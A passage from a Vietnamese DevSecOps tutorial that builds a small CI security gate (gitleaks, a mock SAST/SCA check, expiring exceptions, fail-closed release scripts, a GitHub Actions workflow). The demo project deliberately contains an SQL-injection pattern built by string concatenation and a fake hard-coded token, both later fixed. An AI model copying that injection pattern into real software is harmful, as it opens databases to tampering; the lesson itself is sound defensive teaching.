<tr><td>Build</td><td>Quét ảnh container và tệp mô tả hạ tầng</td><td>5</td><td>Chính sách viết rõ cái gì chặn</td></tr>
<tr><td>Môi trường thử tạm</td><td>DAST (thử gõ cửa app đang chạy), chỉ trên app của chính bạn</td><td>6</td><td>Báo cáo có lỗi tái hiện được</td></tr>
<tr><td>Phát hành</td><td>SBOM (bảng thành phần), chữ ký, provenance (giấy xuất xứ)</td><td>7</td><td>Một lần xác minh hỏng khi tệp bị sửa</td></tr>
<tr><td>Chính đường ống và sau phát hành</td><td>Quyền tối thiểu, chính sách thành mã, hạn vá và chỉ số</td><td>8–10</td><td>Workflow trước và sau khi siết</td></tr></tbody></table>
<p>Ý tưởng này dùng được cho hệ CI khác. Dự án ở công ty outsourcing có thể bắt dùng Jenkins, GitLab hay Azure DevOps vì khách đã chọn. Học cho hiểu <em>cái cổng</em>, còn cú pháp thì tra được.</p>
<h3>Chạy thử từng bước 1: kiểm đồ nghề</h3>
<p>Tạo một thư mục rỗng, ví dụ <code>dso09</code>, lưu mỗi tệp trong bài vào đó đúng tên, và chạy lệnh ngay trong thư mục ấy. Đầu tiên là <code>00-kiem-nen.mjs</code>. Cần Node 22.18 trở lên. Hôm nay chỉ bắt buộc Git và gitleaks; thiếu cái khác cũng được. <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">Bài 0.1</a> (đang soạn) sẽ hướng dẫn dựng lab đầy đủ.</p>
<p><strong>Cài gitleaks ngay bây giờ.</strong> macOS có Homebrew thì chạy lệnh đầu tiên bên dưới. Linux hoặc Windows: tải tệp nén đúng hệ điều hành và loại chip từ <a href="https://github.com/gitleaks/gitleaks/releases">trang Releases chính thức của gitleaks</a>, giải nén, đặt chương trình <code>gitleaks</code> (Windows là <code>gitleaks.exe</code>) vào một thư mục có trong <code>PATH</code> (danh sách thư mục mà terminal dò tìm lệnh). Mở terminal mới rồi kiểm bằng <code>gitleaks version</code>: phải in ra số phiên bản (bài này dùng 8.30.1). Git cũng kiểm tương tự bằng <code>git --version</code>.</p>
<pre><code class="language-bash">brew install gitleaks   # chỉ macOS
gitleaks version</code></pre>
<pre><code class="language-javascript">// Máy bạn đã đủ đồ nghề chưa? Chỉ hỏi phiên bản, không cài, không gọi mạng.
import { execFileSync } from 'node:child_process';

const tools = [
  ['git', ['--version'], 'chapter 0-2'],
  ['gitleaks', ['version'], 'chapter 2'],
  ['shellcheck', ['--version'], 'chapter 5, 8'],
  ['actionlint', ['-version'], 'chapter 8'],
  ['openssl', ['version'], 'chapter 7'],
];

const [major, minor] = process.versions.node.split('.').map(Number);
const nodeOk = major &gt; 22 || (major === 22 &amp;&amp; minor &gt;= 18);
console.log(&#96;node        &#36;{nodeOk ? 'OK     ' : 'TOO OLD'} &#36;{process.versions.node}&#96;);

for (const [name, args, where] of tools) {
  try {
    const text = execFileSync(name, args, { encoding: 'utf8' });
    const version = text.match(/&#92;d+&#92;.&#92;d+&#92;.&#92;d+/)?.[0] ?? '?';
    console.log(&#96;&#36;{name.padEnd(11)} OK      &#36;{version}&#96;);
  } catch {
    console.log(&#96;&#36;{name.padEnd(11)} MISSING (needed in &#36;{where})&#96;);
  }
}</code></pre>
<pre><code class="language-bash">node 00-kiem-nen.mjs</code></pre>
<div class="out">node        OK      26.8.1
git         OK      2.51.1
gitleaks    OK      8.30.1
shellcheck  OK      0.11.0
actionlint  OK      1.7.12
openssl     OK      4.1.0</div>
<p>Đó là phiên bản trên máy soạn (macOS arm64). Máy bạn sẽ khác.</p>
<h3>Bước 2: một dự án nhỏ có ba lỗi, và một cái cổng biết nói không</h3>
<p>Đây là cả khoá thu nhỏ. <code>01-tao-du-an.mjs</code> tạo một LabFlow tí hon có bí mật nằm trong mã, một lỗi <strong>SQL injection</strong> (chữ người dùng bị dán thẳng vào câu truy vấn, nên họ đổi được câu truy vấn) và một phụ thuộc cũ. Mọi thứ đều giả và nằm trong <code>tmp/</code>.</p>
<pre><code class="language-javascript">// Dựng một "LabFlow mini" trong tmp/dso09-labflow: có ba lỗi cố ý. Chỉ dữ liệu GIẢ.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';

const dir = 'tmp/dso09-labflow';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/src&#96;, { recursive: true });

// Lỗi 1: ghép chuỗi vào câu SQL
fs.writeFileSync(&#96;&#36;{dir}/src/rooms.js&#96;, [
  'export function findRoom(db, name) {',
  '  return db.prepare("SELECT id, name FROM rooms WHERE name = &#92;'" + name + "&#92;'").all();',
  '}',
  '',
].join('&#92;n'));

// Lỗi 2: một token GIẢ, ghép LÚC CHẠY nên không nằm sẵn trong mã của bài
const fake = ['gh', 'p_'].join('') + randomBytes(18).toString('hex');
fs.writeFileSync(&#96;&#36;{dir}/src/config.js&#96;, &#96;export const githubToken = "&#36;{fake}";&#92;n&#96;);

// Lỗi 3: một phụ thuộc có "lỗ hổng" (tên gói và mã tư vấn đều GIẢ)
fs.writeFileSync(&#96;&#36;{dir}/package-lock.json&#96;, JSON.stringify({
  name: 'labflow-mini', lockfileVersion: 3,
  packages: {
    '': { name: 'labflow-mini', dependencies: { 'demo-upload': '^1.0.0' } },
    'node_modules/demo-upload': { version: '1.2.0' },
  },
}, null, 2) + '&#92;n');

const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { stdio: 'pipe' });
git('init', '-q', '-b', 'main');
git('config', 'user.name', 'Student');
git('config', 'user.email', 'student@example.invalid');
git('add', '.');
git('commit', '-q', '-m', 'first version');
console.log('created', dir, 'with 1 commit');</code></pre>
<p>Cổng cần hai tệp dữ liệu nhỏ. <code>policy.json</code> ghi cái gì bị chặn và có ngoại lệ nào. <strong>Exception</strong> (ngoại lệ) là giấy phép bằng văn bản cho bỏ qua một cảnh báo trong thời gian giới hạn, như vé đỗ xe tạm: có lý do, người duyệt và ngày hết hạn.</p>
<pre><code class="language-json">{
  "block": ["secret", "sast:high", "sca:critical", "sca:high"],
  "exceptions": [
    {
      "id": "DEMO-2026-0001",
      "reason": "upload route is disabled until the fix is released",
      "approvedBy": "team-lead",
      "expires": "2026-12-31"
    }
  ]
}</code></pre>
<p><code>advisories.json</code> là danh sách lỗ hổng giả (<strong>advisory</strong> là thông báo bảo mật về một lỗ hổng):</p>
<pre><code class="language-json">[
  { "id": "DEMO-2026-0001", "package": "demo-upload", "fixedIn": "1.3.0", "severity": "high" }
]</code></pre>
<p>Giờ tới cái cổng, <code>02-cong.mjs</code>. gitleaks thật quét lịch sử. Hai phép kiểm còn lại là <strong>mô phỏng</strong> cố ý làm thô: chỉ biết một mẫu và một danh sách giả, bỏ sót gần hết những gì công cụ thật tìm được.</p>
<pre><code class="language-javascript">// Cổng bảo mật tí hon. gitleaks là THẬT; phần "SAST" và "SCA" là MÔ PHỎNG rất thô.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';

const here = path.dirname(fileURLToPath(import.meta.url));
const dir = process.argv[2] ?? 'tmp/dso09-labflow';
const today = process.argv[3] ?? new Date().toISOString().slice(0, 10);
const read = (f) =&gt; JSON.parse(fs.readFileSync(f, 'utf8'));
const policy = read(&#96;&#36;{here}/policy.json&#96;);
const findings = [];

// Cổng 1: bí mật trong toàn bộ lịch sử Git (gitleaks thật)
const report = &#96;&#36;{path.resolve(dir)}.gitleaks.json&#96;;
const g = spawnSync('gitleaks', ['git', '--no-banner', '--redact', '--log-level', 'error',
  '--report-format', 'json', '--report-path', report, dir]);
if (g.error || ![0, 1].includes(g.status)) {
  console.log('gitleaks did not run -&gt; gate FAILS (never pass silently)');
  process.exit(2);
}
for (const l of read(report)) findings.push({ kind: 'secret', id: l.RuleID, where: &#96;&#36;{l.File}:&#36;{l.StartLine}&#96; });

// Cổng 2: MÔ PHỎNG SAST — chỉ tìm dòng ghép chuỗi vào câu SELECT
const sources = fs.readdirSync(&#96;&#36;{dir}/src&#96;, { recursive: true }).filter((f) =&gt; /&#92;.(js|ts)$/.test(f));
for (const f of sources.sort()) {
  fs.readFileSync(&#96;&#36;{dir}/src/&#36;{f}&#96;, 'utf8').split('&#92;n').forEach((line, i) =&gt; {
    if (/prepare&#92;(.*SELECT.*["'&#96;]&#92;s*&#92;+/.test(line))
      findings.push({ kind: 'sast:high', id: 'sql-concat', where: &#96;src/&#36;{f}:&#36;{i + 1}&#96; });
  });
}

// Cổng 3: MÔ PHỎNG SCA — so lockfile với danh sách tư vấn GIẢ
const lock = read(&#96;&#36;{dir}/package-lock.json&#96;);
const older = (a, b) =&gt; a.localeCompare(b, 'en', { numeric: true }) &lt; 0; // chỉ đúng với x.y.z
for (const a of read(&#96;&#36;{here}/advisories.json&#96;)) {
  const got = lock.packages[&#96;node_modules/&#36;{a.package}&#96;]?.version;
  if (got &amp;&amp; older(got, a.fixedIn))
    findings.push({ kind: &#96;sca:&#36;{a.severity}&#96;, id: a.id, where: &#96;&#36;{a.package}@&#36;{got}&#96; });
}

// Quyết định: chặn, cảnh báo, hay đang được miễn trừ có hạn
console.log('MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật');
console.log(&#96;date used for exceptions: &#36;{today}&#96;);
let blocked = 0;
for (const f of findings) {
  const ex = policy.exceptions.find((e) =&gt; e.id === f.id);
  let verdict = policy.block.includes(f.kind) ? 'BLOCK' : 'WARN';
  let note = '';
  if (ex &amp;&amp; ex.expires &gt;= today) { verdict = 'EXCEPT'; note = &#96; (until &#36;{ex.expires}, by &#36;{ex.approvedBy})&#96;; }
  else if (ex) note = &#96; (exception expired &#36;{ex.expires})&#96;;
  if (verdict === 'BLOCK') blocked++;
  console.log(&#96;&#36;{verdict.padEnd(6)} &#36;{f.kind.padEnd(9)} &#36;{f.id.padEnd(14)} &#36;{f.where}&#36;{note}&#96;);
}
console.log(&#96;findings: &#36;{findings.length}, blocking: &#36;{blocked}&#96;);
console.log(blocked ? 'GATE: RED' : 'GATE: GREEN');
process.exitCode = blocked ? 1 : 0;</code></pre>
<pre><code class="language-bash">node 01-tao-du-an.mjs
node 02-cong.mjs tmp/dso09-labflow 2026-12-08
echo $?</code></pre>
<p>Tham số cuối cố định “hôm nay” để kết quả của bạn khớp trang này dù bạn học muộn hơn. Bỏ nó thì cổng dùng ngày thật.</p>
<div class="out">created tmp/dso09-labflow with 1 commit
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2026-12-08
BLOCK  secret    github-pat     src/config.js:1
BLOCK  sast:high sql-concat     src/rooms.js:2
EXCEPT sca:high  DEMO-2026-0001 demo-upload@1.2.0 (until 2026-12-31, by team-lead)
findings: 3, blocking: 2
GATE: RED
exit code: 1</div>
<p>Đọc từng dòng: hai cảnh báo chặn, một đang được ngoại lệ che và ghi rõ tới bao giờ, ai duyệt. Dòng <code>GATE: RED</code> là cho người đọc; máy thì đọc mã thoát.</p>
<div class="callout warn"><p><strong>Về dòng <code>exit code:</code>.</strong> <code>02-cong.mjs</code> <em>không</em> in dòng này: output của chính nó dừng ở <code>GATE: …</code>. Máy soạn in thêm dòng đó khi ghi lại output. Muốn tự xem, gõ <code>echo $?</code> ngay sau khi chạy cổng (PowerShell: <code>$LASTEXITCODE</code>). Bạn sẽ thấy đúng một số, <code>1</code> hoặc <code>0</code>. Phải gõ trước mọi lệnh khác, vì nó luôn báo kết quả của lệnh vừa chạy xong. <code>exit code: 1</code> (mã thoát 1) là cách chương trình báo cho CI “tôi hỏng”; CI dừng vì nó.</p></div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Đầu vào</span><span class="lz-t">Kho mã + chính sách</span><span class="lz-d">Mã, lịch sử, lockfile (tệp khoá phiên bản đã cài).</span></div>
<div class="lz-step"><span class="lz-k">Kiểm</span><span class="lz-t">Ba máy quét</span><span class="lz-d">Mỗi cái cho ra cảnh báo theo cùng một khuôn.</span></div>
<div class="lz-step"><span class="lz-k">Quyết</span><span class="lz-t">BLOCK / WARN / EXCEPT</span><span class="lz-d">Luật nằm trong tệp, không nằm trong trí nhớ ai.</span></div>
<div class="lz-step"><span class="lz-k">Đầu ra</span><span class="lz-t">Mã thoát</span><span class="lz-d">0 đi tiếp, khác 0 đường ống dừng.</span></div></div>
<h3>Bước 3: sửa, quét lại, và gặp phần mà xoá không giải quyết được</h3>
<p><code>03-sua.mjs</code> dùng <strong>parameterised query</strong> (truy vấn có tham số: giá trị gửi riêng, không dán vào câu lệnh) và đọc token từ biến môi trường.</p>
<pre><code class="language-javascript">// Sửa SQL và bỏ token khỏi mã. Có chủ ý: CHƯA đụng lịch sử Git.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';

const dir = 'tmp/dso09-labflow';
fs.writeFileSync(&#96;&#36;{dir}/src/rooms.js&#96;, [
  'export function findRoom(db, name) {',
  '  return db.prepare("SELECT id, name FROM rooms WHERE name = ?").all(name);',
  '}',
  '',
].join('&#92;n'));
fs.writeFileSync(&#96;&#36;{dir}/src/config.js&#96;, 'export const githubToken = process.env.GITHUB_TOKEN;&#92;n');
execFileSync('git', ['-C', dir, 'commit', '-qam', 'fix sql, read token from env']);
console.log('committed the fix');</code></pre>
<pre><code class="language-bash">node 03-sua.mjs
node 02-cong.mjs tmp/dso09-labflow 2026-12-08
echo $?</code></pre>
<p>Như ở bước 2, các dòng <code>exit code:</code> trong output ghi lại là do máy soạn in thêm, không phải cổng in. Lệnh <code>echo $?</code> (PowerShell: <code>$LASTEXITCODE</code>) của bạn cho cùng con số.</p>
<div class="out">committed the fix
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2026-12-08
BLOCK  secret    github-pat     src/config.js:1
EXCEPT sca:high  DEMO-2026-0001 demo-upload@1.2.0 (until 2026-12-31, by team-lead)
findings: 2, blocking: 1
GATE: RED
exit code: 1</div>
<p>Cảnh báo SQL đã mất. Bí mật <strong>vẫn đỏ</strong> dù tệp không còn chứa nó, vì nó nằm trong commit đầu. Giống mật khẩu viết lên bảng tin công ty rồi xoá: có thể đã có người chụp lại.</p>
<div class="callout danger"><p><strong>Thứ tự rất quan trọng:</strong> trước hết <strong>thu hồi hoặc xoay</strong> bí mật (làm khoá cũ hết dùng được, cấp khoá mới), báo người phụ trách, xem log sử dụng. Sau đó mới xử lý lịch sử và máy quét.</p></div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>: gỡ bí mật khỏi toàn bộ lịch sử, và phần việc đó không cứu được. Phần mới ở đây là cái cổng xử sự thế nào sau khi đã thu hồi.</p></div>
<p>Khi khoá cũ đã chết, <code>04-chap-nhan-lich-su.mjs</code> ghi <strong>fingerprint</strong> (dấu vân tay của đúng phát hiện đó: commit, tệp, quy tắc, dòng) vào <code>.gitleaksignore</code>. Ở kho thật, tệp này được commit và phải qua review.</p>
<pre><code class="language-javascript">// Sau khi ĐÃ thu hồi token (ở bài này token là giả), ghi dấu vân tay phát hiện cũ vào .gitleaksignore.
import fs from 'node:fs';

const dir = 'tmp/dso09-labflow';
const leaks = JSON.parse(fs.readFileSync(&#96;&#36;{dir}.gitleaks.json&#96;, 'utf8'));
fs.writeFileSync(&#96;&#36;{dir}/.gitleaksignore&#96;,
  '# revoked first; see incident note&#92;n' + leaks.map((l) =&gt; l.Fingerprint).join('&#92;n') + '&#92;n');
console.log('ignored fingerprints:', leaks.length);</code></pre>
<pre><code class="language-bash">node 04-chap-nhan-lich-su.mjs
node 02-cong.mjs tmp/dso09-labflow 2026-12-08
echo $?
node 02-cong.mjs tmp/dso09-labflow 2027-01-01
echo $?</code></pre>
<div class="out">ignored fingerprints: 1
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2026-12-08
EXCEPT sca:high  DEMO-2026-0001 demo-upload@1.2.0 (until 2026-12-31, by team-lead)
findings: 1, blocking: 0
GATE: GREEN
exit code: 0
MÔ PHỎNG (không phải Semgrep/Trivy/OSV-Scanner thật) — gitleaks thì thật
date used for exceptions: 2027-01-01
BLOCK  sca:high  DEMO-2026-0001 demo-upload@1.2.0 (exception expired 2026-12-31)
findings: 1, blocking: 1
GATE: RED
exit code: 1</div>
<p>Xanh vào ngày 2026-12-08, đỏ lại vào 2027-01-01 dù không sửa dòng mã nào: ngoại lệ hết hạn. Đó là chủ ý. Ngoại lệ không có ngày hết sẽ thành lỗ hổng vĩnh viễn mà chẳng ai nhớ.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — bịt miệng không phải là sửa.</strong> Thêm fingerprint vào tệp bỏ qua trước khi thu hồi khoá thì đường ống xanh mà khoá vẫn dùng được. Và tệp chính sách không phải đường duy nhất để tự làm mình xanh: xem danh sách ngay dưới.</p></div>
<p>Mọi thứ cổng đọc đều nằm ngay trong kho mã, nên một pull request có thể sửa cả mã <em>lẫn</em> người chấm. Theo cách xếp tệp ở bước 5, tất cả những thứ sau phải có chủ duyệt:</p>
<table><thead><tr><th>Tệp</th><th>Pull request tự cho mình xanh bằng cách nào</th></tr></thead><tbody><tr><td><code>security/policy.json</code></td><td>Tự thêm ngoại lệ, hoặc bỏ bớt loại trong <code>block</code>.</td></tr>
<tr><td><code>security/advisories.json</code></td><td>Xoá thông báo lỗ hổng hoặc hạ mức nghiêm trọng.</td></tr>
<tr><td><code>security/gate.mjs</code></td><td>Sửa chương trình để luôn thoát 0.</td></tr>
<tr><td><code>.gitleaksignore</code>, <code>.gitleaks.toml</code></td><td>Bỏ qua phát hiện mới (tệp đầu theo fingerprint, tệp sau theo cấu hình).</td></tr>
<tr><td><code>.github/</code> (workflow và <code>CODEOWNERS</code>)</td><td>Bỏ bước chạy cổng hoặc dòng <code>needs</code>, hoặc gỡ tên người duyệt.</td></tr></tbody></table>
<p><code>.github/CODEOWNERS</code> ghi ai phải xem (thay <code>@OWNER</code> bằng tài khoản hoặc nhóm thật có quyền ghi):</p>
<pre><code class="language-text">/security/         @OWNER
/.gitleaksignore   @OWNER
/.gitleaks.toml    @OWNER
/.github/          @OWNER</code></pre>
<div class="callout danger"><p><strong>Chỉ có tệp CODEOWNERS thì không chặn gì</strong>: nó chỉ gửi lời mời duyệt. Trong luật bảo vệ nhánh <code>main</code>, phải bắt buộc đi qua pull request và bật <strong>Require review from Code Owners</strong> (bắt buộc chủ mã duyệt). Tác giả không tự duyệt được pull request của mình, nên cần người thứ hai. Kể cả vậy, chú thích <code>gitleaks:allow</code> trên một dòng ở tệp mã bất kỳ vẫn giấu được dòng đó khỏi gitleaks; đội không muốn thế thì thêm <code>--ignore-gitleaks-allow</code> vào lệnh gitleaks.</p></div>
<h3>Bước 4: cổng không được nối dây thì chẳng chặn gì</h3>
<p>Script biết đỏ mới là nửa cái cổng. Nửa còn lại là bước sau phải <strong>nghe lời</strong>. So hai script phát hành dưới đây. Lưu thành <code>truoc-phat-hanh-loi.sh</code> và <code>truoc-phat-hanh.sh</code>.</p>
<pre><code class="language-bash">#!/bin/sh
# Bản LỖI: chạy cổng rồi phát hành
cd $1
node security/gate.mjs . | tee gate.log
echo "releasing $(git rev-parse --short HEAD)"</code></pre>
<pre><code class="language-bash">#!/bin/sh
# Bản SỬA: cổng đỏ thì dừng ngay
set -eu
cd "$1"
if ! node security/gate.mjs . &gt;gate.log 2&gt;&amp;1; then
  cat gate.log
  echo "gate is red, nothing is released" &gt;&amp;2
  exit 1
fi
echo "releasing $(git rev-parse --short HEAD)"</code></pre>
<p>Chạy trên một dự án có cổng luôn đỏ (cả hai script đều được chạy thật):</p>
<p>Chương trình thử là <code>11-cong-bi-lot.mjs</code>. Lưu cạnh hai script rồi chạy bằng <code>node</code> (cần <code>sh</code>; Windows thì dùng Git Bash hoặc WSL).</p>
<pre><code class="language-javascript">// Chạy THẬT cả hai script trên một dự án có cổng giả luôn đỏ.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync, execFileSync } from 'node:child_process';

const here = path.dirname(fileURLToPath(import.meta.url));
const dir = path.resolve('tmp/dso09-phat-hanh');
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/security&#96;, { recursive: true });
fs.writeFileSync(&#96;&#36;{dir}/security/gate.mjs&#96;, "console.log('GATE: RED');&#92;nprocess.exitCode = 1;&#92;n");
const git = (...a) =&gt; execFileSync('git', ['-C', dir, ...a], { stdio: 'pipe' });
git('init', '-q');
git('-c', 'user.name=Student', '-c', 'user.email=student@example.invalid', 'commit', '-q', '--allow-empty', '-m', 'x');

for (const f of ['truoc-phat-hanh-loi.sh', 'truoc-phat-hanh.sh']) {
  console.log(&#96;== &#36;{f}&#96;);
  const r = spawnSync('sh', [&#96;&#36;{here}/&#36;{f}&#96;, dir], { encoding: 'utf8' });
  process.stdout.write(r.stdout + r.stderr);
  console.log(&#96;exit code: &#36;{r.status}&#96;);
}</code></pre>
<div class="out">== truoc-phat-hanh-loi.sh
GATE: RED
releasing 9ee3bc0
exit code: 0
== truoc-phat-hanh.sh
GATE: RED
gate is red, nothing is released
exit code: 1</div>
<p>Bản lỗi in <code>GATE: RED</code> rồi vẫn phát hành, mã thoát 0. Ở đây có <strong>hai lỗi riêng biệt</strong>, sửa một lỗi thì phát hành vẫn lọt:</p>
<ul><li><strong>Không có gì phản ứng khi lệnh hỏng.</strong> Không có <code>set -e</code> (lệnh nào hỏng thì dừng script), không có <code>if</code> hay <code>|| exit</code>. Shell cứ thế chạy dòng kế tiếp sau một lệnh hỏng. Chỉ bỏ <code>| tee gate.log</code> thì chẳng đổi gì: <code>echo</code> vẫn chạy và script thoát 0.</li><li><strong>Pipe che mất lỗi.</strong> Trong <strong>pipe</strong> (ống nối lệnh <code>a | b</code>), mã thoát là của lệnh cuối, ở đây là <code>tee</code> (chép chữ ra màn hình và vào tệp), và nó thành công. Nên chỉ thêm <code>set -e</code> thì vẫn lọt. <code>pipefail</code> (tuỳ chọn khiến cả ống hỏng khi một lệnh trong ống hỏng) mới bịt được chỗ này.</li></ul>
<table><thead><tr><th>Sửa gì trên bản lỗi</th><th>Cổng đỏ mà vẫn phát hành?</th><th>Mã thoát</th></tr></thead><tbody><tr><td>Chỉ bỏ pipe</td><td>Có</td><td>0</td></tr>
<tr><td>Chỉ thêm <code>set -e</code></td><td>Có</td><td>0</td></tr>
<tr><td>Thêm <code>|| exit 1</code> sau pipe</td><td>Có</td><td>0</td></tr>
<tr><td>Thêm <code>set -eo pipefail</code> (chạy bằng <code>bash</code>)</td><td>Không</td><td>1</td></tr></tbody></table>
<p>Bốn trường hợp này đã chạy thật bằng <code>bash</code>. Muốn dùng <code>pipefail</code> thì chạy bằng <code>bash</code>, vì không phải <code>sh</code> nào cũng hỗ trợ. Bản sửa ở trên đi đường khác: không dùng pipe, và một <code>if</code> kiểm thẳng kết quả của cổng. Sau đó chạy thật <code>shellcheck</code> (công cụ soát lỗi script shell):</p>
<pre><code class="language-bash">shellcheck -f gcc truoc-phat-hanh-loi.sh
echo $?
shellcheck -f gcc truoc-phat-hanh.sh
echo $?</code></pre>
<p>Trong output ghi lại, các dòng <code>== tên-tệp</code> và <code>exit code:</code> do một script bọc ngoài trên máy soạn in thêm; shellcheck không in chúng. <strong>Tệp sạch thì không in gì cả</strong>. Xem mã thoát bằng <code>echo $?</code> (PowerShell: <code>$LASTEXITCODE</code>) ngay sau mỗi lệnh: 0 là sạch, 1 là có nhận xét.</p>
<div class="out">== truoc-phat-hanh-loi.sh
truoc-phat-hanh-loi.sh:3:1: warning: Use 'cd ... || exit' or 'cd ... || return' in case cd fails. [SC2164]
truoc-phat-hanh-loi.sh:3:4: note: Double quote to prevent globbing and word splitting. [SC2086]
exit code: 1
== truoc-phat-hanh.sh
exit code: 0</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “công cụ soát không kêu thì ổn”.</strong> shellcheck báo <code>cd</code> không an toàn và thiếu dấu nháy, nhưng không nói gì về việc kết quả của cổng bị nuốt mất. Trên GitHub Actions cũng có lỗi pipe này khi bước không ghi <code>shell:</code>, vì mặc định trên Linux chạy <code>bash -e</code> không kèm <code>pipefail</code>: đúng dòng “chỉ thêm <code>set -e</code>” ở bảng trên. Cách thử đáng tin cho mọi cái cổng: <strong>cố tình cài một lỗi rồi xác nhận phát hành dừng thật</strong>.</p></div>
<h3>Bước 5: đưa cổng đó lên CI</h3>
<p>Chép <code>02-cong.mjs</code> thành <code>security/gate.mjs</code> trong một kho tập, đặt <code>policy.json</code> và <code>advisories.json</code> cạnh nó. Script cần có thư mục <code>src/</code> và tệp <code>package-lock.json</code>. Lưu workflow này thành <code>.github/workflows/security-gate.yml</code>.</p>
<pre><code class="language-yaml">name: security-gate
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  gate:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '22'
      - name: Install gitleaks, checksum pinned in this file
        env:
          VERSION: '8.30.1'
          SHA256: '551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb'
        run: |
          file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
          curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
          echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
          mkdir -p "$RUNNER_TEMP/bin"
          tar -xzf "$file" -C "$RUNNER_TEMP/bin" gitleaks
          echo "$RUNNER_TEMP/bin" &gt;&gt; "$GITHUB_PATH"
      - name: Run the gate
        run: node security/gate.mjs .

  release:
    needs: [gate]
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    steps:
      - run: echo "release happens here, only after the gate is green"</code></pre>
<div class="callout warn"><p>Ngoại lệ demo hết hạn ngày 2026-12-31, còn CI dùng ngày thật. Nếu bạn thử muộn hơn, đổi <code>expires</code> sang một ngày sắp tới, không thì phụ thuộc cũ cũng chặn bạn.</p></div>
<ul><li><code>permissions: contents: read</code> — token của job chỉ được đọc mã.</li><li>Action được ghim theo <strong>commit SHA</strong> (mã định danh không đổi của một commit), phiên bản ghi ở chú thích.</li><li><code>fetch-depth: 0</code> tải toàn bộ lịch sử; thiếu nó thì quét bí mật không thấy commit cũ.</li><li>Tệp nén gitleaks được đối chiếu checksum (mã kiểm tra của tệp) ghi <strong>trong kho của bạn</strong> rồi mới chạy.</li><li><code>needs: [gate]</code> là sợi dây nối cổng với bước phát hành.</li></ul>
<p><code>actionlint</code> (công cụ soát tệp workflow) được chạy thật trên tệp này và hai bản hỏng: một bản gõ sai tên job, một bản xoá dòng <code>needs</code>. Bạn tự tạo hai bản đó, đặt tên <code>gate-typo.yml</code> và <code>gate-no-needs.yml</code>.</p>
<pre><code class="language-bash">actionlint -no-color -oneline security-gate.yml
echo $?
actionlint -no-color -oneline gate-typo.yml      # needs: [gates]
echo $?
actionlint -no-color -oneline gate-no-needs.yml  # đã xoá dòng needs
echo $?</code></pre>
<p>Giống shellcheck: các dòng <code>== tên-tệp</code> và <code>exit code:</code> là của script bọc ngoài, không phải của <code>actionlint</code>. Tệp không lỗi thì <code>actionlint</code> không in gì; lúc đó <code>echo $?</code> (PowerShell: <code>$LASTEXITCODE</code>) cho 0.</p>
<div class="out">== security-gate.yml
exit code: 0
== gate-typo.yml
gate-typo.yml:35:3: job "release" needs job "gates" which does not exist in this workflow [job-needs]
exit code: 1
== gate-no-needs.yml
exit code: 0</div>
<p>Lỗi gõ sai bị bắt. Dòng bị xoá thì <strong>không</strong>: workflow có hai job không liên quan là hoàn toàn hợp lệ, chúng chỉ chạy song song. Một phép kiểm nhỏ tự viết nói được ý định của bạn. <code>08-noi-cong.mjs</code> cần <code>npm install js-yaml@4.2.0</code> và hai tệp nằm cùng thư mục.</p>
<pre><code class="language-javascript">// Job phát hành có thật sự CHỜ job cổng không? Đọc chính tệp workflow.
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';

const here = path.dirname(fileURLToPath(import.meta.url));
console.log('MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc "needs" theo docs.github.com/en/actions');
for (const file of ['security-gate.yml', 'gate-no-needs.yml']) {
  const { jobs } = yaml.load(fs.readFileSync(&#96;&#36;{here}/&#36;{file}&#96;, 'utf8'));
  const waitsFor = (name, seen = new Set()) =&gt; {
    for (const n of [jobs[name]?.needs ?? []].flat())
      if (!seen.has(n)) { seen.add(n); waitsFor(n, seen); }
    return seen;
  };
  const ok = waitsFor('release').has('gate');
  console.log(&#96;&#36;{file.padEnd(18)} release waits for gate: &#36;{ok ? 'YES' : 'NO -&gt; a red gate does not stop the release'}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc "needs" theo docs.github.com/en/actions
security-gate.yml  release waits for gate: YES
gate-no-needs.yml  release waits for gate: NO -&gt; a red gate does not stop the release</div>
<p>cuongthai.com từng gặp một bất ngờ cùng loại khi phát hành app desktop (19–20/08/2026): <code>concurrency:</code> của GitHub Actions chỉ xếp hàng các lượt chạy, không chặn việc trùng. Thói quen cần mang theo: kiểm xem một cấu hình thật sự làm gì, đừng đoán theo tên.</p>
